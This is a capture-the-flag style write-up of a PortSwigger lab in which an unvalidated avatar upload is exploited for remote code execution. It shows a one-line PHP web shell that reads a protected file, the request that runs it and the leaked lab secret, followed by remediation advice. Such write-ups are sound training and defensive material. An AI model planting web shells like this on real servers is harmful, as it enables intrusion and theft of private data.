---
title: "PortSwigger Lab — Remote Code Execution via Web Shell Upload"
date: 2026-12-15
tags:
  - writeup
  - portswigger
  - file-upload
  - remote-code-execution
  - web-shell
draft: false
---

> [!summary] Executive Summary
> The target application's avatar upload feature performs **no validation whatsoever** on uploaded files — not on extension, not on MIME type, not on content — before storing them directly inside a publicly web-accessible directory (`/files/avatars/`) and serving them back by filename. Since the server executes `.php` files found in that directory, uploading a PHP script disguised as an "avatar" is enough to get arbitrary server-side code execution: simply requesting the uploaded file by its URL runs the script. A minimal one-line PHP web shell is used here to read and exfiltrate the contents of a sensitive file (`/home/carlos/secret`) that only the server process itself should have access to, fully solving the lab in two HTTP requests — one to upload the shell, one to invoke it.

## Reconnaissance & Enumeration

The lab description is explicit about the root cause: no validation is performed on uploaded files before they are stored on the server's filesystem, and the objective is to read `/home/carlos/secret`:

![[fileupload1-1-lab-overview.png]]

Logging in as `wiener` and visiting the account page reveals an avatar upload control:

![[fileupload1-2-my-account-avatar-upload.png]]

Proxying the page load through Burp and filtering HTTP history to image MIME types confirms that, after uploading a normal image, the avatar is subsequently fetched with a simple `GET /files/avatars/<filename>` request — meaning uploaded files are stored and served from a predictable, public path with no access control of their own.

## Exploitation

Rather than first uploading a disguised `.php` file renamed as an image and attempting a content-type bypass, the file-type restriction here was tested directly: a PHP web shell was uploaded with its real `.php` extension and name intact, to confirm the upload function applies **no filtering at all**.

A minimal one-line PHP web shell was created locally:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

This was uploaded directly as `shell.php` through the avatar upload form. The application accepted it without complaint and confirmed where it was stored:

![[fileupload1-3-shell-php-uploaded.png]]

```
The file avatars/shell.php has been uploaded.
```

This single response confirms the full vulnerability: the upload function performs no extension or content-type validation, and the file was written to a publicly reachable path under the exact name supplied by the attacker.

Requesting the uploaded file directly causes the server to execute it as PHP rather than serve it as a static asset, and the script's output — the contents of `/home/carlos/secret` — is returned straight in the HTTP response body:

![[fileupload1-4-repeater-shell-php-secret-leaked.png]]

```http
GET /files/avatars/shell.php HTTP/2

HTTP/2 200 OK
...
DtqXYxFrMfd8E23SaSy7bfdIRogWi8dI
```

The leaked secret, `DtqXYxFrMfd8E23SaSy7bfdIRogWi8dI`, is submitted through the lab's "Submit solution" dialog:

![[fileupload1-5-submit-solution-dialog.png]]

Confirming the lab as solved:

![[fileupload1-6-lab-solved.png]]

## Privilege Escalation

Not applicable in the traditional sense — there is no separate privilege-escalation phase. The web shell itself grants arbitrary code execution in the context of the web server process, which is already a complete compromise of the application; reading `carlos`'s secret file here is simply the lab's way of proving that code execution, but the same shell could equally read any other file the web server process can access, write further files, or pivot deeper into the host.

## Remediation

- **Validate uploaded file type by content, not by filename or declared `Content-Type`.** Inspect the actual file signature/magic bytes server-side and reject anything that is not an expected image format (or whatever file type the feature genuinely needs).
- **Never store uploaded files inside a directory the web server will execute as code.** Even with perfect extension filtering, storing uploads inside a web-root directory is risky; store them outside the webroot entirely, or in a location explicitly configured to disable script execution (e.g. a dedicated static-file host, object storage, or a directory excluded from the PHP handler).
- **Strip or regenerate the filename on upload.** Never let the client dictate the stored filename (including its extension) — generate a random, extension-free or safely-mapped identifier server-side, and serve the file back through a separate download handler rather than directly from the filesystem path.
- **Apply least privilege to the web server process itself** so that, even in the event of code execution, the process cannot read arbitrary files outside what it strictly needs (such as another user's home directory).
- **Run uploaded files/images through a dedicated processing step** (e.g. re-encoding every image via an image library) rather than storing the raw uploaded bytes — this neutralizes embedded scripts even if other defenses fail.

## Lessons Learned

- This is the most fundamental, "textbook" form of unrestricted file upload: zero validation on an endpoint that stores attacker-controlled bytes under an attacker-controlled name, inside a directory the server will execute. Most real-world file-upload vulnerabilities are a variation on bypassing one or more of these controls (extension checks, MIME-type checks, magic-byte checks) rather than their total absence — but the underlying risk is identical.
- A one-line PHP web shell (`file_get_contents`, `system`, `exec`, etc.) is sufficient to prove full remote code execution; there is no need for a more elaborate shell when confirming the vulnerability is the goal — this keeps the attack auditable and avoids introducing unnecessary capability into a lab/test environment.
- This lab is a natural precursor to the [[1 - SSRF - Basic SSRF Against the Local Server|SSRF]] series in this portfolio: both ultimately hinge on a feature that was designed to do something narrow and safe (fetch stock levels, store a profile picture) being coerced into doing something the developer never intended, because the server trusted attacker-controlled input further than it should have.
